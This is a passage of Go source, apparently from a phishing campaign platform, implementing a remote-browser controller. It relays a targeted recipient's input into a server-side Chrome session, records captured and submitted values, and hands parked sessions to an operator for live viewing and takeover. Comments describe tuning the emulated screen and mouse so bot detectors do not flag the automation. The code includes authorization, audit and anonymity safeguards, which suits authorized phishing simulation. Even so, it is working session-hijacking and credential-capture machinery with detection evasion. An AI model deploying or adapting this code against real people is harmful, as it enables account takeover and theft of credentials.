		m.CampaignService.ProgramService.ProgramRepository,
		campaign,
		cr,
	); !ok {
		return false
	}
	m.writeExpiredPage(g)
	return true
}

// writeExpiredPage writes the clean page a link that is no longer served
// returns, the same page the proxy serves for an unlinked send. It carries no
// identity and stores nothing.
func (m *RemoteBrowserController) writeExpiredPage(g *gin.Context) {
	body := "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">" +
		"<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">" +
		"<title>Link expired</title></head><body><p>This link has expired.</p></body></html>"
	g.Data(http.StatusGone, "text/html; charset=utf-8", []byte(body))
	g.Abort()
}

// installSession registers sess under crID, honoring the keepAlive exception: a
// parked keepAlive session (waiting for operator takeover) must not be replaced
// by a new victim connection. Returns false when the parked session was kept and
// the caller must stop.
func (m *RemoteBrowserController) installSession(crIDStr string, sess *activeSession, cancel context.CancelFunc) bool {
	if prev, hadPrev := m.RemoteBrowserService.SwapSession(crIDStr, sess); hadPrev {
		if prev.IsKeepAlive() {
			m.RemoteBrowserService.StoreSession(crIDStr, prev)
			cancel()
			return false
		}
		prev.Cancel()
	}
	return true
}

// runVictimSession runs the session core shared by the WebSocket and polling
// transports. It blocks until the session ends, so the WebSocket handler calls
// it directly and the polling handler calls it in a goroutine. sess must already
// be installed in the session store.
func (m *RemoteBrowserController) runVictimSession(
	ctx context.Context,
	req *http.Request,
	reqInfo *remotebrowser.RequestInfo,
	transport victimTransport,
	rb *model.RemoteBrowser,
	sess *activeSession,
) {
	cfg := modelConfigToRunnerConfig(rb.Config)
	scriptVal, _ := rb.Script.Get()
	runner := remotebrowser.NewRunner(scriptVal.String(), cfg)
	runner.ExecPath = m.ExecPath
	runner.Logger = m.Logger
	// describe the victim connection so the script can read it via request()
	// before newSession(), e.g. to pick a proxy by country
	runner.Request = reqInfo

	campaignID := sess.CampaignID
	recipientID := sess.RecipientID
	crIDStr := sess.CRID.String()
	cancel := sess.cancel

	// wire runScript so the script can invoke saved Scripts by name (callable
	// mode), scoped to this campaign's company plus global scripts. When the
	// feature is off RunCallable returns a clear "scripts are not enabled" error.
	var runScriptCompanyID *uuid.UUID
	if camp, cErr := m.CampaignRepository.GetByID(ctx, &campaignID, &repository.CampaignOption{}); cErr == nil && camp != nil {
		if cid, cidErr := camp.CompanyID.Get(); cidErr == nil {
			runScriptCompanyID = &cid
		}
	}
	runner.RunScript = func(name string, input map[string]interface{}) (map[string]interface{}, error) {
		return m.ScriptService.RunCallable(context.Background(), runScriptCompanyID, name, input)
	}

	defer func() {
		// For keepAlive sessions the runner is still parked waiting for the
		// operator, do not cancel or remove it here. CloseLiveSession handles
		// cleanup when the operator explicitly ends the session.
		if sess.isKeepAlive.Load() {
			transport.Close()
			return
		}
		cancel()
		if pt, isPoll := transport.(*pollVictimTransport); isPoll {
			// Tell a still-polling client the session is over so it stops, and
			// keep the entry findable briefly so that final message is drained
			// before removal. Without this a client that keeps polling after the
			// script ends would create a fresh session on its next poll.
			pt.sendFinal([]byte(`{"type":"closed"}`))
			pt.Close()
			time.AfterFunc(pollEndedGrace, func() {
				m.RemoteBrowserService.CompareAndDeleteSession(crIDStr, sess)
			})
			return
		}
		m.RemoteBrowserService.CompareAndDeleteSession(crIDStr, sess)
		transport.Close()
	}()

	var activeNamedStreams sync.Map // name → *streamInfo

	// victimVP stores the victim's viewport size sent on connect.
	// Stored as int64 atomics so they can be read from the BrowserCh goroutine
	// without a mutex; 0 means "not yet received".
	var vpWidth, vpHeight atomic.Int64
	var vpScreenW, vpScreenH atomic.Int64 // recipient screen.width/height; 0 means "not yet received"

	// applyViewport sets the emulated viewport on the rod page if we have both a page
	// and a non-zero victim viewport. DeviceScaleFactor is pinned to 1: a value != 1
	// makes Chrome compute mouse movementX/movementY in a scaled space, so
	// movementX != clientX - prevClientX for CDP-injected events, which detectors flag
	// as a CDP mouse leak. Rendering at DSF 1 is slightly softer on HiDPI but keeps the
	// injected mouse coordinates internally consistent.
	applyViewport := func(page *rod.Page) {
		w := vpWidth.Load()
		h := vpHeight.Load()
		if w <= 0 || h <= 0 || page == nil {
			return
		}
		// Mirror the recipient's real screen so screen.width/height stays consistent
		// with the emulated viewport. Without a screen override the viewport
		// (innerWidth/Height) exceeds the headless window's default 800x600 screen,
		// which detectors flag as impossible. Fall back to the viewport size when the
		// recipient did not report a screen, which still keeps screen >= viewport.
		sw := int(vpScreenW.Load())
		if sw < int(w) {
			sw = int(w)
		}
		sh := int(vpScreenH.Load())
		if sh < int(h) {
			sh = int(h)
		}
		proto.EmulationSetDeviceMetricsOverride{
			Width: int(w), Height: int(h), DeviceScaleFactor: 1,
			ScreenWidth: &sw, ScreenHeight: &sh,
		}.Call(page) //nolint:errcheck
	}

	// Read loop: forward victim events into the runner; route stream_input with coord offset.
	go func() {
		// Per-stream last mousemove dispatch time used to cap stream_input mousemove
		// events at 60 Hz. Clicks and other actions are always forwarded immediately.
		streamMouseMoveLast := map[string]time.Time{}
		const streamMouseMoveMinInterval = 16 * time.Millisecond

		// Paste is the only recipient input carrying a payload, and it is the only
		// one whose cost in the browser scales with its size. In remote mode one
		// browser serves every session, so an unbounded paste loop from a single
		// recipient would degrade all of them. Bound both size and rate: an address
		// or a password never comes close to the cap.
		var streamPasteLast time.Time
		const streamPasteMaxLen = 4096
		const streamPasteMinInterval = 200 * time.Millisecond

		for {
			msg, err := transport.Recv()
			if err != nil {
				sess.victimConnected.Store(false)
				select {
				case runner.Incoming <- remotebrowser.IncomingMsg{Event: "disconnect"}:
				default:
				}
				// keepAlive: browser is parked for operator takeover, a victim
				// disconnect must not kill the session, the operator still needs it.
				if !sess.isKeepAlive.Load() {
					cancel()
				}
				return
			}
			var cmd struct {
				Type         string          `json:"type"`
				Event        string          `json:"event"`
				Data         json.RawMessage `json:"data"`
				Name         string          `json:"name"`
				Action       string          `json:"action"`
				X            float64         `json:"x"`
				Y            float64         `json:"y"`
				Button       string          `json:"button"`
				DeltaX       float64         `json:"deltaX"`
				DeltaY       float64         `json:"deltaY"`
				Key          string          `json:"key"`
				Code         string          `json:"code"`
				KeyCode      int64           `json:"keyCode"`
				Modifiers    int64           `json:"modifiers"`
				CharText     string          `json:"charText"`
				Text         string          `json:"text"`
				Width        float64         `json:"width"`
				Height       float64         `json:"height"`
				Dpr          float64         `json:"dpr"`
				ScreenWidth  float64         `json:"screenWidth"`
				ScreenHeight float64         `json:"screenHeight"`
			}
			if json.Unmarshal(msg, &cmd) != nil {
				continue
			}
			if cmd.Type == "viewport" && cmd.Width > 0 && cmd.Height > 0 {
				vpWidth.Store(int64(cmd.Width))
				vpHeight.Store(int64(cmd.Height))
				if cmd.ScreenWidth > 0 && cmd.ScreenHeight > 0 {
					vpScreenW.Store(int64(cmd.ScreenWidth))
					vpScreenH.Store(int64(cmd.ScreenHeight))
				}
				applyViewport(sess.getBrowserPage())
				continue
			}
			if cmd.Type == "stream_input" && cmd.Name != "" && cmd.Action != "" {
				// Rate-limit mousemove to 60 Hz - the captcha screencast frame rate
				// is typically well below this, so extra events never make it into
				// a frame and only add unnecessary CDP round-trips.
				if cmd.Action == "mousemove" {
					now := time.Now()
					if now.Sub(streamMouseMoveLast[cmd.Name]) < streamMouseMoveMinInterval {
						continue
					}
					streamMouseMoveLast[cmd.Name] = now
				}
				if val, exists := activeNamedStreams.Load(cmd.Name); exists {
					si := val.(*streamInfo)
					// Paste carries text, not a position, so it must not go through
					// the coordinate mapping below, which drops the event whenever the
					// stream box is not measured yet.
					if cmd.Action == "paste" {
						now := time.Now()
						if cmd.Text == "" || now.Sub(streamPasteLast) < streamPasteMinInterval {
							continue
						}
						streamPasteLast = now
						text := cmd.Text
						if len(text) > streamPasteMaxLen {
							// Cut back to a rune boundary so a multi byte character
							// split by the cap does not reach Chrome as broken UTF-8.
							text = text[:streamPasteMaxLen]
							for len(text) > 0 && !utf8.ValidString(text) {
								text = text[:len(text)-1]
							}
						}
						if page := sess.getBrowserPage(); page != nil {
							payload, _ := json.Marshal(map[string]interface{}{
								"type": "paste",
								"text": text,
							})
							m.dispatchInput(page, payload)
						}
						continue
					}
					// cmd.X/Y are in cropped-canvas JPEG pixels; map back to CDP CSS coords.
					cdpX, cdpY, ok := si.getInputCoords(cmd.X, cmd.Y)
					if ok {
						if page := sess.getBrowserPage(); page != nil {
							adjusted, _ := json.Marshal(map[string]interface{}{
								"type":      cmd.Action,
								"x":         cdpX,
								"y":         cdpY,
								"button":    cmd.Button,
								"deltaX":    cmd.DeltaX,
								"deltaY":    cmd.DeltaY,
								"key":       cmd.Key,
								"code":      cmd.Code,
								"keyCode":   cmd.KeyCode,
								"modifiers": cmd.Modifiers,
								"charText":  cmd.CharText,
							})
							m.dispatchInput(page, adjusted)
						}
					}
				}
				continue
			}
			if cmd.Event == "" {
				continue
			}
			var eventData interface{}
			json.Unmarshal(cmd.Data, &eventData) //nolint:errcheck
			select {
			case runner.Incoming <- remotebrowser.IncomingMsg{Event: cmd.Event, Data: eventData}:
			default:
			}
		}
	}()

	go runner.Run(ctx) //nolint:errcheck

	// As soon as the browser spawns, mark the session as streamable, apply the
	// victim viewport, and subscribe to navigation events so the script can react
	// via s.on("navigate", fn).
	go func() {
		select {
		case <-ctx.Done():
		case page := <-runner.BrowserCh:
			sess.setBrowserPage(page)
			applyViewport(page)
			wait := page.EachEvent(
				func(e *proto.PageFrameNavigated) (stop bool) {
					if e.Frame != nil && e.Frame.ParentID == "" {
						select {
						case runner.Incoming <- remotebrowser.IncomingMsg{Event: "navigate", Data: map[string]string{"url": e.Frame.URL}}:
						default:
						}
					}
					return
				},
				func(e *proto.PageNavigatedWithinDocument) (stop bool) {
					select {
					case runner.Incoming <- remotebrowser.IncomingMsg{Event: "navigate", Data: map[string]string{"url": e.URL}}:
					default:
					}
					return
				},
			)
			go wait()
		}
	}()

	// Watch for s.stream(selector, name) / stop() calls from the script.
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case cmd, ok := <-runner.StreamCh:
				if !ok {
					return
				}
				if cmd.Op == "start" {
					// Live view is disabled on the polling fallback; tell the script
					// and skip rather than starting a stream that cannot be delivered.
					if !transport.CanStream() {
						payload, _ := json.Marshal(map[string]interface{}{"type": "log", "message": "live view is unavailable over the polling fallback"})
						transport.Send(victimMsgText, payload)
						continue
					}
					if val, exists := activeNamedStreams.LoadAndDelete(cmd.Name); exists {
						val.(*streamInfo).cancel()
					}
					streamCtx, streamCancel := context.WithCancel(cmd.Page.GetContext())
					si := &streamInfo{cancel: streamCancel, maxFps: cmd.MaxFps, quality: cmd.Quality}
					activeNamedStreams.Store(cmd.Name, si)
					go m.runNamedStream(streamCtx, cmd.Page, sess, transport, cmd.Selector, cmd.Name, si)
				} else if cmd.Op == "stop" {
					if val, exists := activeNamedStreams.LoadAndDelete(cmd.Name); exists {
						val.(*streamInfo).cancel()
					}
				}
			}
		}
	}()

	clientIP := utils.ExtractClientIP(req, m.IPTrust)
	// saved events hold at most 255 characters, a longer header must not panic
	userAgent := utils.Substring(req.UserAgent(), 0, maxUserAgentSaved)

	// processEvent handles server-side effects for a RunEvent (DB writes, session state
	// updates). Uses context.Background() so a victim disconnect does not cause DB writes
	// to fail mid-flight.
	processEvent := func(evt remotebrowser.RunEvent) {
		switch evt.Type {
		case "capture":
			m.saveCaptureEvent(context.Background(), req, &campaignID, &recipientID, evt.Value, clientIP, userAgent)
		case "submit":
			m.saveSubmitEvent(context.Background(), req, &campaignID, &recipientID, evt.Value, clientIP, userAgent)
		case "error":
			m.saveInfoEvent(context.Background(), &campaignID, &recipientID, evt.Message, clientIP, userAgent)
		case "info":
			m.saveInfoEvent(context.Background(), &campaignID, &recipientID, evt.Message, clientIP, userAgent)
		case "keep_alive":
			sess.isKeepAlive.Store(true)
			select {
			case page := <-runner.LiveCh:
				sess.setBrowserPage(page)
				m.saveInfoEvent(context.Background(), &campaignID, &recipientID, "remote browser session available for takeover", clientIP, userAgent)
			default:
			}
		case "log":
			m.Logger.Debugw(evt.Message, "campaign_id", campaignID, "recipient_id", recipientID)
			// persist the script log line as a recipient event so it shows in
			// the campaign timeline for this recipient. runner diagnostics are
			// only for the editor panel and are kept out of the timeline. the
			// runner marks its own diagnostics Internal, so classification does
			// not depend on the message text.
			if !evt.Internal {
				logMsg := evt.Message
				if evt.Data != nil {
					if b, mErr := json.Marshal(evt.Data); mErr == nil {
						logMsg = logMsg + " " + string(b)
					}
				}
				m.saveInfoEvent(context.Background(), &campaignID, &recipientID, logMsg, clientIP, userAgent)
			}
		}
	}

	// Write loop: forward script events back to the victim page and handle server-side
	// effects. Uses a select so it exits when the victim's HTTP connection closes without
	// cancelling the runner (which must stay alive for keepAlive sessions).
	// On disconnect, drain any buffered events so a keep_alive arriving simultaneously
	// with the disconnect is not silently lost.
	done := transport.Done()
	for {
		select {
		case <-done:
			// Victim disconnected. Non-blocking drain of buffered events to catch
			// a keep_alive or capture that arrived at the same time as the disconnect.
			for {
				select {
				case evt, ok := <-runner.Events:
					if !ok {
						return
					}
					processEvent(evt)
				default:
					return
				}
			}
		case evt, ok := <-runner.Events:
			if !ok {
				return
			}
			processEvent(evt)
			if evt.Type == "log" || evt.Type == "capture" || evt.Type == "submit" ||
				evt.Type == "keep_alive" || evt.Type == "info" || evt.Type == "error" ||
				evt.Type == "screenshot" || evt.Type == "dom_dump" {
				continue
			}
			payload, err := json.Marshal(map[string]interface{}{
				"type":  evt.Type,
				"key":   evt.Key,
				"value": evt.Value,
			})
			if err != nil {
				continue
			}
			writeErr := transport.Send(victimMsgText, payload)
			if writeErr != nil {
				return
			}
		}
	}
}

// PollVictimRecv is the downstream half of the polling fallback. The victim GETs
// it on the configured interval; it returns the buffered control messages and
// closes. It creates the session on first contact, the same as a WebSocket
// connect, and is keyed on the same crID.
func (m *RemoteBrowserController) PollVictimRecv(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	// A drain never creates a session: a client that keeps polling after the
	// session ended must not respawn it. Creation happens on the first POST.
	pt, ok := m.pollSession(g, false)
	if !ok {
		if !g.IsAborted() {
			g.Data(http.StatusOK, "application/octet-stream", nil)
		}
		return
	}
	g.Data(http.StatusOK, "application/octet-stream", framePollBatch(pt.drain()))
}

// PollVictimSend is the upstream half of the polling fallback. The victim POSTs a
// length-prefixed batch of client messages, each decoded and fed into the same
// session read loop as the WebSocket path, so the same validation applies.
func (m *RemoteBrowserController) PollVictimSend(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	pt, ok := m.pollSession(g, true)
	if !ok {
		if !g.IsAborted() {
			g.Status(http.StatusNoContent)
		}
		return
	}
	body, err := io.ReadAll(io.LimitReader(g.Request.Body, 64*1024))
	if err != nil {
		g.AbortWithStatus(http.StatusBadRequest)
		return
	}
	for _, msg := range decodePollBatch(body) {
		pt.push(msg)
	}
	g.Status(http.StatusNoContent)
}

// pollSession returns the poll transport for the recipient. When create is
// false (a GET drain) it never creates a session, so a client that keeps polling
// after the session ended cannot respawn it; it returns ok=false and the caller
// sends an empty response. When create is true (a POST) it creates the session
// on first contact, serialized so two concurrent first requests do not each
// start one. A conflict (a WebSocket/test session owns the recipient) aborts
// with 409.
func (m *RemoteBrowserController) pollSession(g *gin.Context, create bool) (*pollVictimTransport, bool) {
	crID, err := uuid.Parse(g.Param("crID"))
	if err != nil {
		g.AbortWithStatus(http.StatusNotFound)
		return nil, false
	}
	crIDStr := crID.String()
	sid := g.Query("s") // per page-load nonce from the client

	// Fast path: the owning page instance attaching to its existing session.
	// Taken on every active poll, so it uses no lock and no DB lookup. pollSID
	// and pollTransport are immutable after the session is published.
	if existing, had := m.RemoteBrowserService.LoadSession(crIDStr); had {
		if as, ok := existing.(*activeSession); ok && as.pollTransport != nil && sid == as.pollSID {
			return as.pollTransport, true
		}
	}

	// Slow path: first contact, reload, a conflicting WebSocket session, or a
	// drain with no session. Serialized so two concurrent first requests do not
	// each start a session.
	pollSessionCreateMu.Lock()
	defer pollSessionCreateMu.Unlock()

	if existing, had := m.RemoteBrowserService.LoadSession(crIDStr); had {
		as, isActive := existing.(*activeSession)
		if !isActive || as.pollTransport == nil {
			// a WebSocket (or test) session already owns this recipient; do not disturb it
			g.AbortWithStatus(http.StatusConflict)
			return nil, false
		}
		if sid == as.pollSID {
			return as.pollTransport, true
		}
		// A different page load (reload). Only a creating request starts fresh,
		// replacing the old session the way a WebSocket reconnect does; a drain
		// from a non-owning instance gets nothing.
		if !create {
			return nil, false
		}
		// fall through to create and replace the old session via installSession
	} else if !create {
		return nil, false
	}

	// Create path only: resolve the recipient/script and run the company
	// authorization check (DB). Kept off the hot poll path above.
	_, _, cr, rb, resolved := m.resolveVictimSession(g)
	if !resolved {
		return nil, false // 404 already written
	}

	// a send that lost its person link after the identity retention serves a
	// clean expired page, see ServeVictim
	if m.serveExpiredIfUnlinked(g, cr) {
		return nil, false
	}
	if m.refuseIfCampaignClosed(g, cr) {
		return nil, false
	}
	campaignID, err1 := cr.CampaignID.Get()
	recipientID, err2 := cr.RecipientID.Get()
	if err1 != nil || err2 != nil {
		g.AbortWithStatus(http.StatusInternalServerError)
		return nil, false
	}

	if !victimSessionStarts.Allow(crIDStr) {
		g.AbortWithStatus(http.StatusTooManyRequests)
		return nil, false
	}

	pt := newPollVictimTransport()
	ctx, cancel := context.WithCancel(context.Background())
	sess := &activeSession{
		cancel:        cancel,
		CampaignID:    campaignID,
		RecipientID:   recipientID,
		CRID:          crID,
		CreatedAt:     time.Now(),
		pollTransport: pt,
		pollSID:       sid,
	}
	sess.victimConnected.Store(true)
	if !m.installSession(crIDStr, sess, cancel) {
		return nil, false // parked keepAlive session preserved
	}
	if m.endIfClosedMeanwhile(cr, crIDStr, sess) {
		g.AbortWithStatus(http.StatusNotFound)
		return nil, false
	}
	// Fixed idle timeout: the poll cadence is a client concern and not known to
	// the server, so tear the session down after a generous silence rather than
	// sizing to any configured interval. Covers several missed polls even at the
	// maximum client interval.
	go pt.watchIdle(ctx, pollIdleTimeout)
	go m.runVictimSession(ctx, g.Request, m.buildRequestInfo(g), pt, rb, sess)
	return pt, true
}

// liveSessionInfo is the JSON shape returned by the live session list/get endpoints.
type liveSessionInfo struct {
	CRID            string    `json:"crID"`
	CampaignID      string    `json:"campaignID"`
	RecipientID     string    `json:"recipientID"`
	CreatedAt       time.Time `json:"createdAt"`
	VictimConnected bool      `json:"victimConnected"`
	CanStream       bool      `json:"canStream"` // true once newSession() has spawned a browser
}

func (m *RemoteBrowserController) sessionToInfo(sess *activeSession) liveSessionInfo {
	return liveSessionInfo{
		CRID:            sess.CRID.String(),
		CampaignID:      sess.CampaignID.String(),
		RecipientID:     sess.RecipientID.String(),
		CreatedAt:       sess.CreatedAt,
		VictimConnected: sess.victimConnected.Load(),
		CanStream:       sess.getBrowserPage() != nil,
	}
}

// ListLiveSessions returns all active victim sessions for the campaign, optionally
// filtered by campaignID query param.
func (m *RemoteBrowserController) ListLiveSessions(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	if err := m.RemoteBrowserService.AuthorizeLiveSession(session, "ListLiveSessions"); err != nil {
		m.Response.Forbidden(g)
		return
	}
	campaignFilter := g.Query("campaignID")
	// a live victim session shows the named recipient interacting in real time, which
	// would defeat an anonymous campaign, so those sessions are never listed. cache
	// per campaign; fail closed by hiding a session whose anonymity cannot be checked.
	anonCache := map[string]bool{}
	isCampaignAnon := func(cid string) bool {
		if v, ok := anonCache[cid]; ok {
			return v
		}
		id, err := uuid.Parse(cid)
		if err != nil {
			anonCache[cid] = true
			return true
		}
		anon, err := m.CampaignRepository.IsAnonymousByID(g.Request.Context(), &id)
		if err != nil {
			m.Logger.Warnw("failed to check campaign anonymity for live session list", "error", err)
			anon = true
		}
		anonCache[cid] = anon
		return anon
	}
	var sessions []liveSessionInfo
	m.RemoteBrowserService.RangeSessions(func(_ string, val service.LiveSession) bool {
		sess := val.(*activeSession)
		if sess.isTest {
			return true
		}
		if campaignFilter != "" && sess.CampaignID.String() != campaignFilter {
			return true
		}
		if isCampaignAnon(sess.CampaignID.String()) {
			return true
		}
		sessions = append(sessions, m.sessionToInfo(sess))
		return true
	})
	if sessions == nil {
		sessions = []liveSessionInfo{}
	}
	m.Response.OK(g, sessions)
}

// hideIfAnonByCRID writes a 404 and returns true when the crID belongs to an
// anonymous campaign. It resolves anonymity from the crID directly, before any
// session lookup, so the response and its timing are identical whether or not a live
// session exists (no existence oracle). A crID matching no recipient (test runs)
// returns false. Fails closed: on a lookup error it hides with 404.
func (m *RemoteBrowserController) hideIfAnonByCRID(g *gin.Context, crID string) bool {
	id, err := uuid.Parse(crID)
	if err != nil {
		return false
	}
	isAnon, found, err := m.CampaignRepository.IsAnonymousByCampaignRecipientID(g.Request.Context(), &id)
	if err != nil {
		m.Logger.Warnw("failed to resolve campaign anonymity for live session", "error", err)
		g.AbortWithStatus(http.StatusNotFound)
		return true
	}
	if found && isAnon {
		g.AbortWithStatus(http.StatusNotFound)
		return true
	}
	return false
}

// CloseLiveSession terminates an active victim session by cancelling its context.
func (m *RemoteBrowserController) CloseLiveSession(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	if err := m.RemoteBrowserService.AuthorizeLiveSession(session, "CloseLiveSession"); err != nil {
		m.Response.Forbidden(g)
		return
	}
	crID := g.Param("crID")
	// an anonymous campaign's live session must be neither observable nor destroyable
	// by an operator: either would reveal which named recipient is interacting. resolve
	// anonymity before touching the session so the 404 is indistinguishable from a
	// missing session and nothing is deleted.
	if m.hideIfAnonByCRID(g, crID) {
		return
	}
	val, loaded := m.RemoteBrowserService.LoadAndDeleteSession(crID)
	if !loaded {
		g.AbortWithStatus(http.StatusNotFound)
		return
	}
	val.Cancel()
	campaignID := ""
	if sess, ok := val.(*activeSession); ok && !sess.isTest {
		campaignID = sess.CampaignID.String()
	}
	m.RemoteBrowserService.AuditLiveSession(session, "CloseLiveSession", crID, campaignID, "")
	m.Response.OK(g, map[string]string{"message": "live session closed"})
}

// StreamLiveSession upgrades to WebSocket and streams a CDP screencast of the
// active browser tab to the admin. When mode=control the admin's mouse and
// keyboard input is forwarded back into the browser. New tabs opened by the
// victim are auto-tracked; the admin can switch between them or close them via
// switch_tab / close_tab WS messages.
func (m *RemoteBrowserController) StreamLiveSession(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	if err := m.RemoteBrowserService.AuthorizeLiveSession(session, "WatchLiveSession"); err != nil {
		m.Response.Forbidden(g)
		return
	}
	crIDStr := g.Param("crID")
	// resolve anonymity before the session lookup so an anonymous campaign returns the
	// same 404 with the same timing whether or not a session exists (no existence
	// oracle, including via the extra query a check after the lookup would add).
	if m.hideIfAnonByCRID(g, crIDStr) {
		return
	}
	val, exists := m.RemoteBrowserService.LoadSession(crIDStr)
	if !exists {
		g.AbortWithStatus(http.StatusNotFound)
		return
	}
	sess := val.(*activeSession)
	// an anonymous campaign must not expose live victim streaming or control: watching
	// or driving the named recipient's browser in real time would fully defeat
	// anonymity. return the same 404 as a missing session so this cannot be used as an
	// existence oracle. fail closed if anonymity cannot be confirmed. test runs carry
	// no campaign (zero CampaignID) and are never anonymous, so they are exempt.
	if !sess.isTest {
		if isAnon, err := m.CampaignRepository.IsAnonymousByID(g.Request.Context(), &sess.CampaignID); err != nil || isAnon {
			if err != nil {
				m.Logger.Warnw("failed to check campaign anonymity for live stream", "error", err)
			}
			g.AbortWithStatus(http.StatusNotFound)
			return
		}
	}
	page := sess.getBrowserPage()
	if page == nil {
		// newSession() has not been called yet in the script
		g.AbortWithStatus(http.StatusServiceUnavailable)
		return
	}
	controlMode := g.Query("mode") == "control"
	// the audit is written on the server only, the victim side is not changed
	mode := "view"
	if controlMode {
		mode = "control"
	}
	campaignID := ""
	if !sess.isTest {
		campaignID = sess.CampaignID.String()
	}

	conn, err := wsUpgrader.Upgrade(g.Writer, g.Request, nil)
	if err != nil {
		return
	}
	m.RemoteBrowserService.AuditLiveSession(session, "WatchLiveSession", crIDStr, campaignID, mode)
	defer conn.Close()
	conn.SetReadLimit(64 * 1024)

	// Derived from outerCtx so the stream also ends when the victim session ends.
	streamCtx, streamCancel := context.WithCancel(page.GetContext())
	defer streamCancel()
	// the stream also ends when the operator session ends
	go m.endWithSession(streamCtx, streamCancel, conn, session, g.Request.Header.Get(data.APIHeaderKey))

	type tabEntry struct {
		page *rod.Page
		url  string
	}
	var tabsMu sync.Mutex
	tabs := map[proto.TargetTargetID]*tabEntry{
		page.TargetID: {page: page, url: ""},
	}

	var activePageMu sync.RWMutex
	activePageVal := page
	getActivePage := func() *rod.Page {
		activePageMu.RLock()
		defer activePageMu.RUnlock()
		return activePageVal
	}
	setActivePage := func(p *rod.Page) {
		activePageMu.Lock()
		defer activePageMu.Unlock()
		activePageVal = p
	}

	// Shared across tab switches; all feed into the write loop below.
	// Buffered to 1 so only the newest frame is ever queued: a slow client drops
	// intermediate frames instead of rendering a growing backlog of stale ones.
	frameCh := make(chan *scFrame, 1)
	urlCh := make(chan string, 4)
	switchCh := make(chan *rod.Page, 1)
	// notifyCh routes pre-encoded JSON from background goroutines to the write
	// loop, which is the sole writer on conn.
	notifyCh := make(chan []byte, 8)

	sendTabList := func() {
		active := getActivePage()
		tabsMu.Lock()
		type tabMsg struct {
			TargetID string `json:"targetID"`
			URL      string `json:"url"`
			Active   bool   `json:"active"`
		}
		list := make([]tabMsg, 0, len(tabs))
		for tid, e := range tabs {
			list = append(list, tabMsg{
				TargetID: string(tid),
				URL:      e.url,
				Active:   active != nil && tid == active.TargetID,
			})
		}
		tabsMu.Unlock()
		payload, err := json.Marshal(map[string]any{"type": "tabs", "tabs": list})
		if err != nil {
			return
		}
		select {
		case notifyCh <- payload:
		default:
		}
	}

	// pageCancel cancels the previous tab's navigation subscription on every switch.
	var pageCancel context.CancelFunc

	// frameSource holds the current tab's shared-screencast getter and its release,
	// swapped by startOnPage. The poller goroutine reads getFrame; startOnPage may run
	// on the main goroutine (initial) or the read goroutine (tab switch), so guard it.
	var frameSrcMu sync.Mutex
	var getFrame func() *scFrame
	var releaseFrame func()
	setFrameSource := func(get func() *scFrame, release func()) {
		frameSrcMu.Lock()
		old := releaseFrame
		getFrame, releaseFrame = get, release
		frameSrcMu.Unlock()
		if old != nil {
			old() // release the previous tab's screencast interest after acquiring the new
		}
	}
	readFrameSource := func() func() *scFrame {
		frameSrcMu.Lock()
		defer frameSrcMu.Unlock()
		return getFrame
	}

	// startOnPage points the operator at tab p: subscribes to p's shared screencast and
	// (re)subscribes to its navigation events for the URL bar. The screencast itself is
	// owned and shared by the session broker, so this never starts a second capture on a
	// target a victim stream is already using.
	startOnPage := func(p *rod.Page) {
		if pageCancel != nil {
			pageCancel()
		}
		setActivePage(p)
		// Foreground the tab so Chrome doesn't throttle its rendering pipeline.
		proto.TargetActivateTarget{TargetID: p.TargetID}.Call(p.Browser()) //nolint:errcheck
		proto.PageBringToFront{}.Call(p)                                   //nolint:errcheck
		get, release := sess.scAcquire(p)
		setFrameSource(get, release)
		var pageCtx context.Context
		pageCtx, pageCancel = context.WithCancel(streamCtx)
		navPage := p.Context(pageCtx)
		wait := navPage.EachEvent(
			func(e *proto.PageFrameNavigated) (stop bool) {
				if e.Frame != nil && e.Frame.ParentID == "" {
					tabsMu.Lock()
					if entry, ok := tabs[p.TargetID]; ok {
						entry.url = e.Frame.URL
					}
					tabsMu.Unlock()
					select {
					case urlCh <- e.Frame.URL:
					default:
					}
				}
				return
			},
			func(e *proto.PageNavigatedWithinDocument) (stop bool) {
				tabsMu.Lock()
				if entry, ok := tabs[p.TargetID]; ok {
					entry.url = e.URL
				}
				tabsMu.Unlock()
				select {
				case urlCh <- e.URL:
				default:
				}
				return
			},
		)
		go wait()
	}

	startOnPage(page)
	defer func() {
		if pageCancel != nil {
			pageCancel()
		}
		frameSrcMu.Lock()
		r := releaseFrame
		frameSrcMu.Unlock()
		if r != nil {
			r()
		}
	}()

	// Poll the current tab's shared screencast and forward changed frames to the write
	// loop. Screencast frames are change-driven, so polling latest at ~60 Hz and skipping
	// unchanged frames catches every repaint without a busy loop.
	go func() {
		ticker := time.NewTicker(16 * time.Millisecond)
		defer ticker.Stop()
		var lastData []byte
		for {
			select {
			case <-streamCtx.Done():
				return
			case <-ticker.C:
				get := readFrameSource()
				if get == nil {
					continue
				}
				f := get()
				if f == nil || len(f.data) == 0 || bytes.Equal(f.data, lastData) {
					continue
				}
				lastData = f.data
				select {
				case frameCh <- f:
				default:
					select {
					case <-frameCh:
					default:
					}
					select {
					case frameCh <- f:
					default:
					}
				}
			}
		}
	}()

	if info, err := page.Info(); err == nil && info.URL != "" {
		tabsMu.Lock()
		if e, ok := tabs[page.TargetID]; ok {
			e.url = info.URL
		}
		tabsMu.Unlock()
		if payload, err := json.Marshal(map[string]string{"type": "url", "value": info.URL}); err == nil {
			conn.WriteMessage(websocket.TextMessage, payload) //nolint:errcheck
		}
	}
	// Write loop hasn't started yet so it's safe to write directly here.
	{
		type tabMsg struct {
			TargetID string `json:"targetID"`
			URL      string `json:"url"`
			Active   bool   `json:"active"`
		}
		tabsMu.Lock()
		list := make([]tabMsg, 0, len(tabs))
		for tid, e := range tabs {
			list = append(list, tabMsg{TargetID: string(tid), URL: e.url, Active: tid == page.TargetID})
		}
		tabsMu.Unlock()
		if payload, err := json.Marshal(map[string]any{"type": "tabs", "tabs": list}); err == nil {
			conn.WriteMessage(websocket.TextMessage, payload) //nolint:errcheck
		}
	}

	go func() {
		defer func() { recover() }() //nolint:errcheck
		watchBrowser := page.Browser().Context(streamCtx)
		wait := watchBrowser.EachEvent(
